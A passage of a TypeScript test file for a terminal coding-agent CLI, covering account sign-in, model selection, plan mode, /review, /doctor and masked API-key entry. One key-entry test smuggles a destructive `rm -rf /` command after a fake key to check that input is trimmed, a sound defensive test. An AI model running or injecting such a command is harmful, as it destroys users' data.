  const { store, session } = await makeStore(scripted([]).send, {
    account: {
      ...account,
      async login(o) {
        const exit = await account.login(o)
        o.say(`${note}\n`)
        return exit
      },
    },
    sendFor: keyless(scripted([]).send),
  })
  store.submit('/login')
  await waitFor(store, (s) => s.picker)
  store.pick('polytrope')
  await waitFor(store, (s) => s.picker?.title.includes(CODE))
  approve()
  expect(await lastNotice(store, 3)).toBe(`Now using ${GATEWAY_MODEL}.`)
  const notices = store.get().items.filter((i) => i.kind === 'notice')
  expect(notices.map((i) => [i.tone, i.text])).toEqual([
    ['ok', 'Signed in to Polytrope as ada-laptop. The token is in the keychain.'],
    ['info', note],
    ['ok', `Now using ${GATEWAY_MODEL}.`],
  ])
  expect(store.get().status.model).toBe(GATEWAY_MODEL)
  expect(session.model).toBe(GATEWAY_MODEL)
})

test('a sign-in leaves a model that can run as it is', async () => {
  const { account, approve } = fakeAccount()
  const { store } = await makeStore(scripted([]).send, { account })
  store.submit('/login')
  await waitFor(store, (s) => s.picker)
  store.pick('polytrope')
  await waitFor(store, (s) => s.picker?.title.includes(CODE))
  approve()
  expect(await lastNotice(store, 1)).toBe(
    'Signed in to Polytrope as ada-laptop. The token is in the keychain.',
  )
  await waitFor(store, (s) => s.picker === null)
  await new Promise((resolve) => setTimeout(resolve, 50))
  expect(store.get().items.filter((i) => i.kind === 'notice')).toHaveLength(1)
  expect(store.get().status.model).toBe('anthropic/claude-haiku-5-5')
})

test("/model's Polytrope row, not signed in, starts the sign-in", async () => {
  const { account, approve } = fakeAccount()
  const { store } = await makeStore(scripted([]).send, {
    account,
    sendFor: keyless(scripted([]).send),
    accountModels: async () => null,
  })
  store.submit('/model')
  await waitFor(store, (s) => s.picker?.kind === 'model')
  store.pick('polytrope')
  await waitFor(store, (s) => s.picker?.title.includes(CODE))
  approve()
  expect(await lastNotice(store, 2)).toBe(`Now using ${GATEWAY_MODEL}.`)
})

test('esc on the code cancels the sign-in at once, and leaving cancels it too', async () => {
  const { account, seen } = fakeAccount()
  const { store } = await makeStore(scripted([]).send, { account })
  store.submit('/login')
  await waitFor(store, (s) => s.picker)
  store.pick('polytrope')
  await waitFor(store, (s) => s.picker?.title.includes(CODE))
  store.pick(null)
  expect(seen.aborted).toBe(true)
  expect(await lastNotice(store, 1)).toBe('Sign-in cancelled.')
  store.submit('/login')
  await waitFor(store, (s) => s.picker?.kind === 'login' && !s.picker.title.includes(CODE))
  store.pick('polytrope')
  await waitFor(store, (s) => s.picker?.title.includes(CODE))
  seen.aborted = false
  await store.quit()
  expect(seen.aborted).toBe(true)
})

test('esc or leaving before the code arrives cancels the sign-in at once, and nothing is saved', async () => {
  for (const how of ['esc', 'quit'] as const) {
    const { account, seen } = fakeAccount({ slowCode: true })
    const { store } = await makeStore(scripted([]).send, { account })
    store.submit('/login')
    await waitFor(store, (s) => s.picker)
    store.pick('polytrope')
    const getting = await waitFor(store, (s) => s.picker)
    expect(getting.title).toBe('Signing in to Polytrope · esc cancels')
    if (how === 'esc') {
      store.pick(null)
      expect(await lastNotice(store, 1)).toBe('Sign-in cancelled.')
    } else await store.quit()
    expect(seen.aborted).toBe(true)
    expect(seen.saved).toBe(false)
  }
})

test('/login and /logout wait while the agent works, so a running turn keeps the token it uses', async () => {
  const { account, seen } = fakeAccount()
  let release = () => {}
  let sent = false
  const send: Send = (request) =>
    new Promise((resolve) => {
      sent = true
      release = () => resolve(scripted([[reply('ok')]]).send(request))
    })
  const { store } = await makeStore(send, { account })
  store.submit('go')
  await waitFor(store, (s) => s.busy)
  store.submit('/login')
  expect(await lastNotice(store, 1)).toBe(
    '/login cannot run while the agent works. Press esc to stop it, then try again.',
  )
  store.submit('/logout')
  expect(await lastNotice(store, 2)).toBe(
    '/logout cannot run while the agent works. Press esc to stop it, then try again.',
  )
  expect(store.get().picker).toBeNull()
  // The turn's call is answered only once it is made.
  await vi.waitFor(() => expect(sent).toBe(true))
  release()
  await waitFor(store, (s) => !s.busy)
  expect(seen.saved).toBe(false)
})

test('the balance is read again after /login and /logout', async () => {
  const { account, approve } = fakeAccount()
  const balance = vi.fn(async () => ({ leftUsd: 1, planPct: null }))
  const { store } = await makeStore(scripted([]).send, {
    account,
    balance,
    model: 'polytrope/anthropic/claude-haiku-5.5',
    sendFor: () => scripted([]).send,
  })
  await waitFor(store, (s) => s.status.balance)
  expect(balance).toHaveBeenCalledTimes(1)
  store.submit('/logout')
  await lastNotice(store, 1)
  await vi.waitFor(() => expect(balance).toHaveBeenCalledTimes(2))
  store.submit('/login')
  await waitFor(store, (s) => s.picker)
  store.pick('polytrope')
  await waitFor(store, (s) => s.picker?.title.includes(CODE))
  approve()
  await lastNotice(store, 2)
  await vi.waitFor(() => expect(balance).toHaveBeenCalledTimes(3))
})

test("/logout gives the CLI's lines; one that could not finish needs you", async () => {
  const { account } = fakeAccount()
  const { store } = await makeStore(scripted([]).send, { account })
  store.submit('/logout')
  expect(await lastNotice(store, 1)).toBe('Signed out of Polytrope.')
  const kept: Account = {
    ...account,
    async logout(say) {
      say('The keychain could not be read, so its token was kept and Polytrope was not told.\n')
      return 1
    },
  }
  const { store: other } = await makeStore(scripted([]).send, { account: kept })
  other.submit('/logout')
  await lastNotice(other, 1)
  expect(other.get().items.at(-1)).toMatchObject({ kind: 'notice', tone: 'needsYou' })
})

test("without an account (the demo, or under an agent's command) /login and /logout say so", async () => {
  const { store } = await makeStore(scripted([]).send)
  const line =
    "Signing in to Polytrope is not available here: in the demo, or under an agent's command."
  store.submit('/login')
  expect(await lastNotice(store, 1)).toBe(line)
  store.submit('/logout')
  expect(await lastNotice(store, 2)).toBe(line)
})

const GATEWAY = {
  id: 'anthropic/claude-haiku-5.5',
  name: 'Claude Haiku 5.5',
  pricing: { promptPerMillion: 0.1, completionPerMillion: 0.5 },
}

test("/model groups Polytrope's models, Anthropic's, the one in use, then this folder's recent ones; openai-chat only at the address in use", async () => {
  const { send } = scripted([])
  const { sendFor } = addressed(send)
  // Earlier sessions in this folder: one at the address in use, one at another, one unpriced.
  for (const [model, baseUrl] of [
    ['openai-chat/old-local', LOCAL],
    ['openai-chat/elsewhere', 'https://other.example/v1'],
    ['anthropic/claude-unknown-1', undefined],
  ] as const) {
    const old = await openSession({ home, cwd: work })
    await old.setModel(model, { baseUrl })
    await old.close()
  }
  const session = await openSession({ home, cwd: work })
  await session.setModel('openai-chat/local-model', { baseUrl: LOCAL })
  await writeFile(
    join(home, 'config.json'),
    JSON.stringify({ routes: { 'openai-chat': { baseUrl: LOCAL } } }),
  )
  const { store } = await makeStore(send, {
    session,
    model: 'openai-chat/local-model',
    baseUrl: LOCAL,
    sendFor,
    routes: wayRoutes({ stored: { anthropic: SENTINEL, [chatId(LOCAL)]: SENTINEL } }).routes,
    accountModels: async () => [GATEWAY],
  })
  store.submit('/model')
  const picker = await waitFor(store, (s) => s.picker)
  const ids = picker.rows.map((r) => r.id)
  expect(ids[0]).toBe('polytrope/anthropic/claude-haiku-5.5')
  expect(ids.slice(1, 1 + KNOWN_MODELS.length)).toEqual(KNOWN_MODELS.map((m) => `anthropic/${m}`))
  expect(ids.slice(1 + KNOWN_MODELS.length)).toEqual([
    'anthropic/claude-unknown-1',
    'openai-chat/local-model',
    'openai-chat/old-local',
    'openai',
    'openrouter',
    'gemini',
  ])
  expect(picker.rows.find((r) => r.id === 'openai-chat/local-model')?.detail).toMatch(/in use$/)
  expect(picker.rows.find((r) => r.id === 'openai-chat/old-local')?.detail).toBe(
    'Another address · used here before',
  )
})

test('/model: ctrl+d keeps a model for this project, its own choice again takes it back, and enter wins over it', async () => {
  const { send } = scripted([])
  const { store } = await makeStore(send, {
    model: 'anthropic/claude-haiku-5-5',
    sendFor: () => send,
    routes: wayRoutes({ stored: { anthropic: SENTINEL } }).routes,
    accountModels: async () => [GATEWAY],
  })
  const list = async () => {
    store.submit('/model')
    return waitFor(store, (s) => s.picker?.kind === 'model' && s.picker)
  }
  const said = (text: string) => waitFor(store, (s) => textsOf(s).at(-1) === text)
  const id = 'polytrope/anthropic/claude-haiku-5.5'
  expect((await list()).keys?.map((k) => k.key)).toEqual(['t', 'd'])
  store.pick(id, undefined, 'd')
  await said(`New sessions in this project start with ${id}.`)
  expect(store.get().status.model).toBe(id)
  expect(storedModel(home, work)).toBe(id)
  // Of this project alone: nothing is kept for the others.
  expect(readConfig(home).model).toBeUndefined()
  const row = (await list()).rows.find((r) => r.id === id)
  expect(row?.cells?.columns.at(-1)).toBe('project default · current')
  store.pick(id, undefined, 'd')
  await said('This project has no default model of its own now.')
  expect(storedModel(home, work)).toBeUndefined()
  await list()
  store.pick(id, undefined, 'd')
  await said(`New sessions in this project start with ${id}.`)
  // Enter is "next time too": what was kept for the project alone does not come back over it.
  await list()
  store.pick('anthropic/claude-haiku-5-5')
  await said('This project has no default model of its own now.')
  expect([storedModel(home, work), readConfig(home).model]).toEqual([
    undefined,
    'anthropic/claude-haiku-5-5',
  ])
})

test('/model notes say only what a price or a name shows', async () => {
  const priced = (id: string, i: number | null, out: number | null) => ({
    id,
    name: id,
    pricing: { promptPerMillion: i, completionPerMillion: out },
  })
  const { store } = await makeStore(scripted([]).send, {
    routes: wayRoutes().routes,
    accountModels: async () => [
      priced('a/dear', 3, 15),
      priced('b/cheap', 0.07, 0.28),
      priced('c/unknown', null, null),
      priced('d/nothing', 0, 0),
      priced('e/small:free', 0, 0),
      priced('openrouter/auto', null, null),
    ],
  })
  store.submit('/model')
  const { rows } = await waitFor(store, (s) => s.picker)
  expect(rows.slice(0, 6).map((r) => r.cells?.columns.at(-1))).toEqual([
    'Polytrope account',
    'cheapest paid · Polytrope account',
    'Polytrope account',
    'free, may be busy · Polytrope account',
    'free, may be busy · Polytrope account',
    'picks per task · Polytrope account',
  ])
})

test('/model reads every route’s key at once: a locked keychain is waited for once, not once a route', async () => {
  let open = 0
  let most = 0
  const w = wayRoutes()
  w.routes.read = async () => {
    open++
    most = Math.max(most, open)
    await new Promise((done) => setTimeout(done, 20))
    open--
    return null
  }
  const { store } = await makeStore(scripted([]).send, { routes: w.routes })
  store.submit('/model')
  await waitFor(store, (s) => s.picker)
  expect(most).toBe(ROUTES.filter((r) => r.kind === 'key').length)
})

test('/model says what to set for a provider it cannot reach: Polytrope sign-in, a key, an address', async () => {
  const { send } = scripted([])
  const { store } = await makeStore(send, {
    // As cli.ts: no key for anthropic, no address for openai-chat.
    sendFor: (model, baseUrl) => {
      if (model.startsWith('openai-chat/') && !baseUrl)
        throw new Error('openai-chat needs --base-url.')
      if (model.startsWith('anthropic/'))
        throw new Error(
          'ANTHROPIC_API_KEY is not set. Set it and start again, or pick another model with /model.',
        )
      return send
    },
    routes: wayRoutes().routes,
    // Not signed in.
    accountModels: async () => null,
  })
  store.submit('/model')
  const picker = await waitFor(store, (s) => s.picker)
  expect(picker.rows[0]).toEqual({
    id: 'polytrope',
    label: 'Polytrope',
    detail: 'not signed in: /login signs in, then its models are listed here',
  })
  // Every key way is a row that adds its key; the model in use is still there to go back to.
  expect(picker.rows.slice(1, -1).map((r) => r.id)).toEqual([
    'anthropic',
    'openai',
    'openrouter',
    'gemini',
    'openai-chat',
  ])
  expect(picker.rows.at(-1)).toMatchObject({
    id: 'anthropic/claude-haiku-5-5',
    label: 'anthropic/claude-haiku-5-5',
    detail: 'Anthropic · in use',
  })
  // A row that names no model says what to do, and leaves the model as it is.
  store.pick('polytrope')
  expect(await lastNotice(store, 1)).toBe(
    'Polytrope: not signed in: /login signs in, then its models are listed here.',
  )
  expect(store.get().status.model).toBe('anthropic/claude-haiku-5-5')
})

test('/model to a gateway model mid-session sends no other address to Polytrope, and a turn goes there', async () => {
  const { send, bodies } = scripted([[reply('ok')]])
  const { asked, sendFor } = addressed(send)
  const session = await openSession({ home, cwd: work })
  await session.setModel('openai-chat/local-model', { baseUrl: LOCAL })
  const { store } = await makeStore(send, {
    session,
    model: 'openai-chat/local-model',
    baseUrl: LOCAL,
    sendFor,
    accountModels: async () => [GATEWAY],
  })
  store.submit('/model')
  await waitFor(store, (s) => s.picker)
  store.pick('polytrope/anthropic/claude-haiku-5.5')
  await waitFor(store, (s) => s.status.model === 'polytrope/anthropic/claude-haiku-5.5')
  expect(session.meta.baseUrl).toBeUndefined()
  await run(store, 'hi')
  expect(asked.at(-1)).toEqual(['polytrope/anthropic/claude-haiku-5.5', undefined])
  expect(bodies[0]?.model).toBe('anthropic/claude-haiku-5.5')
})

const toolNames = (body: Json | undefined) =>
  ((body?.tools ?? []) as { name: string }[]).map((t) => t.name)

test('/plan turns plan mode on and off: the status says it, a turn in it is offered no edit or write, the one after is', async () => {
  const { send, bodies } = scripted([[reply('The plan.')], [reply('Done.')]])
  const { store } = await makeStore(send)
  store.submit('/plan')
  expect(await lastNotice(store, 1)).toBe(
    'Plan mode: the agent investigates and proposes; edit and write are not offered, and with the sandbox off no command runs. /plan again leaves it.',
  )
  expect(store.get().status.plan).toBe(true)
  // Its plain-mode form: /status says it too.
  store.submit('/status')
  await waitFor(store, (s) =>
    s.items.some((i) => i.kind === 'notice' && i.text.includes('· plan mode: read-only')),
  )
  await run(store, 'how would you split the module?')
  expect(toolNames(bodies[0])).not.toContain('edit')
  expect(toolNames(bodies[0])).not.toContain('write')
  expect(JSON.stringify(bodies[0]?.input)).toContain('Plan mode')
  store.submit('/plan')
  expect(await lastNotice(store, 2)).toBe('Plan mode off: the agent may change files again.')
  expect(store.get().status.plan).toBe(false)
  await run(store, 'do it')
  expect(toolNames(bodies[1])).toContain('edit')
  expect(toolNames(bodies[1])).toContain('write')
})

test('plan mode is kept in the session: a restart resumes in it, /fork copies it, /clear keeps it, /resume follows each session', async () => {
  const { send, bodies } = scripted([[reply('first')], [reply('again')], [reply('done')]])
  const { store, session } = await makeStore(send)
  await run(store, 'hello')
  store.submit('/plan')
  await lastNotice(store, 1)
  // A restart, or a crash: the session's folder opened again. Leaving waits for /plan's write.
  await store.quit(true)
  expect(session.meta.plan).toBe(true)
  const { store: again } = await makeStore(send, {
    session: await openSession({ home, cwd: work, resume: session.id }),
  })
  expect(again.get().status.plan).toBe(true)
  await run(again, 'next')
  expect(toolNames(bodies[1])).not.toContain('write')
  again.submit('/fork')
  await waitFor(again, (s) => s.picker)
  again.pick('here')
  const forked = (await lastNotice(again, 1))?.match(/^Forked into session (\S+)\./)?.[1]
  expect(again.get().status.plan).toBe(true)
  // /clear keeps it: the person turned it on for the work in this folder, not for one conversation.
  again.submit('/clear')
  expect(await lastNotice(again, 2)).toBe('New session. The last one is kept: /resume.')
  expect(again.get().status.plan).toBe(true)
  again.submit('/plan')
  expect(await lastNotice(again, 3)).toMatch(/^Plan mode off/)
  await run(again, 'do it')
  expect(toolNames(bodies[2])).toContain('write')
  // /resume follows the session moved to: the fork is in plan mode.
  again.submit('/resume')
  await waitFor(again, (s) => s.picker)
  again.pick(forked ?? '')
  await waitFor(again, (s) => s.status.plan === true)
})

test('/plan while the agent works takes effect from the next turn, and says so', async () => {
  const { send } = scripted([[reply('a')], [reply('b')]])
  const { store } = await makeStore(send)
  store.submit('first')
  await waitFor(store, (s) => s.busy)
  store.submit('/plan')
  expect(await lastNotice(store, 1)).toMatch(/^Plan mode from the next turn: /)
  await waitFor(store, (s) => !s.busy)
})

test('/review runs its turn in plan mode, queued behind a turn too; the turn after it is not', async () => {
  const { send, bodies } = scripted([[reply('a')], [reply('No findings.')], [reply('ok')]])
  const { store } = await makeStore(send)
  await repo()
  store.submit('first')
  await waitFor(store, (s) => s.busy)
  store.submit('/review')
  await waitFor(store, (s) => !s.busy && bodies.length === 2)
  expect(toolNames(bodies[0])).toContain('write')
  expect(toolNames(bodies[1])).not.toContain('write')
  expect(toolNames(bodies[1])).not.toContain('edit')
  expect(JSON.stringify(bodies[1]?.input)).toContain('Change no file.')
  expect(store.get().status.plan).toBeFalsy()
  await run(store, 'thanks')
  expect(toolNames(bodies[2])).toContain('write')
})

test('a queued /review never becomes a steer: the writable turn does not take it, it runs read-only after', async () => {
  let release = () => {}
  const held = new Promise<void>((resolve) => {
    release = resolve
  })
  const { send, bodies } = streamed([
    { output: [call('write', { path: 'a.txt', content: 'a' })], hold: held },
    [reply('ok')],
    [reply('No findings.')],
  ])
  const { store } = await makeStore(send)
  await repo()
  store.submit('go')
  await waitFor(store, (s) => s.busy)
  store.submit('/review')
  await waitFor(store, (s) => s.queue.length === 1)
  expect(store.steerQueued()).toBe(false)
  expect(store.get().queue[0]?.steer).toBe(false)
  release()
  await waitFor(store, (s) => !s.busy && bodies.length === 3)
  expect(JSON.stringify(bodies[1]?.input)).not.toContain('Change no file.')
  expect(JSON.stringify(bodies[2]?.input)).toContain('Change no file.')
  expect(toolNames(bodies[2])).not.toContain('write')
})

test('a queued /review given back, by a stop or by ↑, comes back as the /review it was, to run read-only again', async () => {
  let release = () => {}
  const held = new Promise<void>((resolve) => {
    release = resolve
  })
  const { send } = streamed([
    { output: [reply('one')], hold: held },
    { output: [reply('two')], hold: held },
  ])
  const { store } = await makeStore(send)
  await repo()
  store.submit('first')
  await waitFor(store, (s) => s.streaming !== '')
  store.submit('/review main')
  await waitFor(store, (s) => s.queue.length === 1)
  expect(store.takeQueue()).toEqual([
    expect.objectContaining({ text: '/review main', readOnly: true }),
  ])
  store.submit('/review main')
  await waitFor(store, (s) => s.queue.length === 1)
  store.interrupt()
  await waitFor(store, (s) => !s.busy)
  expect(store.takeDraft()).toBe('/review main')
  release()
})

test('a /review whose turn cannot start goes back to the input as the /review it was', async () => {
  const { store } = await makeStore(streamed([]).send, {
    sendFor: () => {
      throw new Error('ANTHROPIC_API_KEY is not set.')
    },
  })
  await repo()
  store.submit('/review')
  await waitFor(store, (s) => !s.busy && s.draft !== null)
  expect(store.takeDraft()).toBe('/review')
})

test('/doctor prints one line per check, ✓ in the ok tone and ▲ with its fix in the warning tone, from what is in use', async () => {
  const { send } = scripted([])
  const seen: unknown[] = []
  const { store, session } = await makeStore(send, {
    model: 'openai-chat/local-model',
    baseUrl: LOCAL,
    doctor: async (live) => {
      seen.push(live)
      return [
        { ok: true, line: 'Sandbox on (bwrap)' },
        { ok: false, line: 'git is not installed', fix: 'install git' },
      ]
    },
  })
  store.submit('/doctor')
  await waitFor(store, (s) => s.items.filter((i) => i.kind === 'notice').length >= 2)
  const notices = store.get().items.flatMap((i) => (i.kind === 'notice' ? [i] : []))
  expect(notices.map((n) => [n.tone, n.text])).toEqual([
    ['ok', '✓ Sandbox on (bwrap)'],
    ['warn', '▲ git is not installed · fix: install git'],
  ])
  expect(seen).toEqual([
    {
      model: 'openai-chat/local-model',
      baseUrl: LOCAL,
      sandbox: 'off',
      sessions: join(session.dir, '..'),
    },
  ])
})

test('/doctor masks each key in use in its lines, as every notice is', async () => {
  const { store } = await makeStore(scripted([]).send, {
    secrets: () => [SECRET],
    doctor: async () => [{ ok: true, line: `Address: https://proxy.example/${SECRET}/v1` }],
  })
  store.submit('/doctor')
  expect(await lastNotice(store, 1)).toBe('✓ Address: https://proxy.example/****/v1')
})

test('/doctor says so where it cannot run', async () => {
  const { store } = await makeStore(scripted([]).send)
  store.submit('/doctor')
  expect(await lastNotice(store, 1)).toBe('/doctor is not available here.')
})

// Adding a key: the steps drive `addKey` through the store, with a fake keychain and a fake network.
const SENTINEL = `sk-ant-sentinel-${'Z9'.repeat(20)}4f2a`
const HEAD = SENTINEL.slice(0, -4)
const textsOf = (state: State) => state.items.flatMap((i) => (i.kind === 'notice' ? [i.text] : []))

async function keySteps(
  o: {
    keychain?: boolean
    save?: 'keychain' | 'file' | 'locked'
    status?: number
    body?: string
    plain?: boolean
    route?: string
    removeFails?: boolean
  } = {},
) {
  const events: string[] = []
  const requests: string[] = []
  const removed: string[] = []
  const done: [string, string[]][] = []
  let backs = 0
  const routes: NonNullable<CommandContext['routes']> = {
    read: async () => null,
    save: async (id) => {
      events.push(`save ${id}`)
      return o.save ?? 'keychain'
    },
    remove: async (id) => {
      if (o.removeFails) throw new Error('the keychain is busy')
      removed.push(id)
      return []
    },
    where: () => 'keychain',
    env: {},
    keychain: o.keychain ?? true,
    note: () => void events.push('note'),
    fetch: (async (input: RequestInfo | URL) => {
      events.push('fetch')
      requests.push(String(input))
      const status = o.status ?? 200
      return new Response(
        o.body ?? JSON.stringify({ data: [{ id: 'gpt-x' }], has_more: false, first_id: null }),
        { status, headers: { 'content-type': 'application/json' } },
      )
    }) as typeof fetch,
  }
  const { store, session } = await makeStore(scripted([]).send, {
    routes,
    ...(o.plain && { plain: true }),
  })
  opened.run = async (ctx) => {
    const route = o.route ? ROUTES.find((r) => r.id === o.route) : undefined
    await addKey(ctx, {
      ...(route && { route }),
      back: () => void backs++,
      done: (r, models) => void done.push([r.id, models]),
    })
  }
  store.submit('/theme')
  const step = (kind: string) =>
    waitFor(store, (s) => (s.picker?.kind === kind && !s.picker.busy ? s.picker : undefined))
  return { store, session, events, requests, removed, done, backs: () => backs, step }
}

test('the key steps list the key routes with the spec’s words', async () => {
  const t = await keySteps()
  try {
    const picker = await t.step('provider')
    expect(picker.title).toBe('An API key: which provider?')
    expect(picker.rows.map((r) => [r.label, r.detail])).toEqual([
      ['Anthropic', 'also the monthly API credits of a Max, Ultra or Team plan'],
      ['OpenAI', ''],
      ['OpenRouter', ''],
      ['Google Gemini', 'also the monthly cloud credits of a Google AI Pro or Ultra plan'],
      ['Another address', 'any OpenAI-compatible endpoint'],
    ])
    t.store.pick(null)
    await waitFor(t.store, (s) => !s.picker)
    expect(t.backs()).toBe(1)
  } finally {
    opened.run = null
  }
})

test('an accepted key is saved and the line says where it is', async () => {
  for (const [keychain, save, line, foot] of [
    [
      true,
      'keychain',
      '✓ Anthropic accepted the key. It is in the keychain.',
      'It is checked with one free request, then kept in the system keychain.',
    ],
    [
      false,
      'file',
      '✓ Anthropic accepted the key. This system has no keychain, so it is in ~/.stellarator/auth, readable only by you.',
      'It is checked with one free request, then kept in ~/.stellarator/auth, readable only by you.',
    ],
  ] as const) {
    const t = await keySteps({ keychain, save })
    try {
      t.store.pick('anthropic')
      const picker = await t.step('key')
      expect(picker).toMatchObject({
        title: 'Paste your Anthropic key · enter saves · esc goes back',
        input: 'masked',
        foot: [
          foot,
          'It is never shown again, never sent to the model, and never given to a command.',
        ],
      })
      t.store.pick('input', SENTINEL)
      await waitFor(t.store, (s) => !s.picker)
      expect(textsOf(t.store.get()).at(-1)).toBe(line)
      expect(t.done).toEqual([['anthropic', ['gpt-x']]])
      expect(JSON.parse(await readFile(join(home, 'config.json'), 'utf8'))).toEqual({
        model: 'anthropic/claude-haiku-5-5',
        routes: { anthropic: {} },
      })
    } finally {
      opened.run = null
      await rm(join(home, 'config.json'), { force: true })
    }
  }
})

test('the key is masked before the request leaves', async () => {
  const t = await keySteps()
  try {
    t.store.pick('anthropic')
    await t.step('key')
    t.store.pick('input', SENTINEL)
    await waitFor(t.store, (s) => !s.picker)
    expect(t.events).toEqual(['note', 'fetch', 'save anthropic'])
  } finally {
    opened.run = null
  }
})

test('a refused key stays on its step, saves nothing, and none of the provider’s words are shown', async () => {
  const t = await keySteps({
    status: 401,
    body: JSON.stringify({ error: { message: `invalid x-api-key ${SENTINEL}` } }),
  })
  try {
    t.store.pick('anthropic')
    await t.step('key')
    t.store.pick('input', SENTINEL)
    await lastNotice(t.store, 1)
    const again = await t.step('key')
    expect(again.title).toBe('Paste your Anthropic key · enter saves · esc goes back')
    expect(textsOf(t.store.get())).toEqual([
      '▲ Anthropic refused this key (401). Paste it again, or esc.',
    ])
    expect(t.events).toEqual(['note', 'fetch'])
    expect(t.done).toEqual([])
    expect(existsSync(join(home, 'config.json'))).toBe(false)
    expect(JSON.stringify(t.store.get())).not.toContain(HEAD)
  } finally {
    opened.run = null
  }
})

test('a locked keychain is a line with a way on', async () => {
  const t = await keySteps({ save: 'locked' })
  try {
    t.store.pick('anthropic')
    await t.step('key')
    t.store.pick('input', SENTINEL)
    await lastNotice(t.store, 1)
    await t.step('key')
    expect(textsOf(t.store.get())).toEqual([
      '▲ The keychain is locked, so the key was not saved. Unlock it and paste the key again, or esc.',
    ])
    expect(t.done).toEqual([])
    expect(existsSync(join(home, 'config.json'))).toBe(false)
  } finally {
    opened.run = null
  }
})

test('an unreachable provider, and one out of credit, are not a refusal', async () => {
  const down = await keySteps({ status: 500, body: '{}' })
  try {
    down.store.pick('anthropic')
    await down.step('key')
    down.store.pick('input', SENTINEL)
    await lastNotice(down.store, 1)
    await down.step('key')
    expect(textsOf(down.store.get())).toEqual([
      '▲ Anthropic could not be reached (HTTP 500), so the key was not checked or saved. Paste it again, or esc.',
    ])
    expect(down.events).not.toContain('save anthropic')
  } finally {
    opened.run = null
  }
  const broke = await keySteps({ status: 429, body: '{}' })
  try {
    broke.store.pick('anthropic')
    await broke.step('key')
    broke.store.pick('input', SENTINEL)
    await waitFor(broke.store, (s) => !s.picker)
    expect(textsOf(broke.store.get()).at(-1)).toBe(
      '✓ The key for Anthropic could not be checked. It is in the keychain.',
    )
    expect(broke.done).toHaveLength(1)
  } finally {
    opened.run = null
  }
})

test('a short paste sends no request and a key is trimmed and cut at its line break', async () => {
  const t = await keySteps()
  try {
    t.store.pick('anthropic')
    await t.step('key')
    t.store.pick('input', 'a'.repeat(15))
    await lastNotice(t.store, 1)
    await t.step('key')
    expect(textsOf(t.store.get())).toEqual([
      '▲ That is too short to be a key. Paste it again, or esc.',
    ])
    expect(t.events).toEqual([])
    t.store.pick('input', `  ${SENTINEL}\nrm -rf /\n`)
    await waitFor(t.store, (s) => !s.picker)
    expect(t.events).toEqual(['note', 'fetch', 'save anthropic'])
  } finally {
    opened.run = null
  }
})

test('another address asks its address first, and refuses one addressProblem refuses', async () => {
  const t = await keySteps()
  try {
    t.store.pick('openai-chat')
    const asked = await t.step('address')
    expect(asked).toMatchObject({
      title: 'Another address: type its address · enter goes on · esc goes back',
      input: 'plain',
    })
    t.store.pick('input', 'http://10.0.0.5/v1')
    await lastNotice(t.store, 1)
    await t.step('address')
    t.store.pick('input', 'https://u:p@h/v1?key=1')
    await lastNotice(t.store, 2)
    await t.step('address')
    expect(textsOf(t.store.get())).toEqual([
      '▲ That is not an address a key can be sent to: it must be https (http only for this computer).',
      '▲ That is not an address a key can be sent to: it carries a name or password.',
    ])
    expect(t.requests).toEqual([])
    t.store.pick('input', 'https://a.example/v1')
    const key = await t.step('key')
    expect(key.title).toBe('Paste the key for a.example · enter saves · esc goes back')
    t.store.pick('input', SENTINEL)
    await waitFor(t.store, (s) => !s.picker)
    expect(t.requests).toEqual(['https://a.example/v1/models'])
    expect(textsOf(t.store.get()).at(-1)).toBe(
      '✓ The key for a.example could not be checked. It is in the keychain.',
    )
    expect(JSON.parse(await readFile(join(home, 'config.json'), 'utf8'))).toEqual({
      model: 'openai-chat/gpt-x',
      routes: { 'openai-chat': { baseUrl: 'https://a.example/v1' } },
    })
  } finally {
    opened.run = null
  }
})

test('a config that cannot be written takes the key back out', async () => {
  await writeFile(join(home, 'config.json'), '{ broken')
  const t = await keySteps()
  try {
    t.store.pick('openai-chat')
    await t.step('address')
    t.store.pick('input', 'https://a.example/v1')
    await t.step('key')
    t.store.pick('input', SENTINEL)
    await lastNotice(t.store, 1)
    await t.step('key')
    expect(t.removed).toEqual([chatId('https://a.example/v1')])
    expect(textsOf(t.store.get()).at(-1)).toMatch(/^▲ The key was not saved: .*could not be read/)
    expect(t.done).toEqual([])
  } finally {
    opened.run = null
  }
})

test('the first key saved becomes the model when none is set, and no other does', async () => {
  await writeFile(join(home, 'config.json'), JSON.stringify({ model: 'openrouter/x/y' }))
  const t = await keySteps()
  try {
    t.store.pick('openai')
    await t.step('key')
    t.store.pick('input', SENTINEL)
    await waitFor(t.store, (s) => !s.picker)
    expect(JSON.parse(await readFile(join(home, 'config.json'), 'utf8'))).toEqual({
      model: 'openrouter/x/y',
      routes: { openai: {} },
    })
  } finally {
    opened.run = null
  }
})

test('the key is in no transcript item, no history line and no session file', async () => {
  for (const status of [200, 401]) {
    const t = await keySteps({ status, body: JSON.stringify({ error: { message: SENTINEL } }) })
    try {
      t.store.pick('anthropic')
      await t.step('key')
      t.store.pick('input', SENTINEL)
      await lastNotice(t.store, 1).catch(() => {})
      await waitFor(t.store, (s) => !s.picker || (s.picker.kind === 'key' && !s.picker.busy))
      expect(JSON.stringify(t.store.get().items)).not.toContain(HEAD)
      expect(JSON.stringify(t.store.get())).not.toContain(HEAD)
      expect(t.store.history().join('\n')).not.toContain(HEAD)
      const files = await readdir(t.session.dir, { recursive: true })
      for (const file of files) {
        const path = join(t.session.dir, file)
        if ((await stat(path)).isFile()) expect(await readFile(path, 'utf8')).not.toContain(HEAD)
      }
    } finally {
      opened.run = null
    }
  }
})

test('esc at each screen goes back one', async () => {
  const t = await keySteps()
  try {
    t.store.pick('openai-chat')
    await t.step('address')
    t.store.pick('input', 'https://a.example/v1')
    await t.step('key')
    t.store.pick(null)
    await t.step('address')
    t.store.pick(null)
    await t.step('provider')
    t.store.pick('anthropic')
    await t.step('key')
    t.store.pick(null)
    await t.step('provider')
    expect(t.backs()).toBe(0)
    t.store.pick(null)
    await waitFor(t.store, (s) => !s.picker)
    expect(t.backs()).toBe(1)
  } finally {
    opened.run = null
  }
})

test('with a route it opens that route’s step; another address asks its address again', async () => {
  const fixed = await keySteps({ route: 'anthropic' })
  try {
    await fixed.step('key')
    fixed.store.pick(null)
    await waitFor(fixed.store, (s) => !s.picker)
    expect(fixed.backs()).toBe(1)
  } finally {
    opened.run = null
  }
  const other = await keySteps({ route: 'openai-chat' })
  try {
    await other.step('address')
    other.store.pick(null)
    await waitFor(other.store, (s) => !s.picker)
    expect(other.backs()).toBe(1)
  } finally {
    opened.run = null
  }
})

test('plain mode names login key for every key route, and opens no field', async () => {
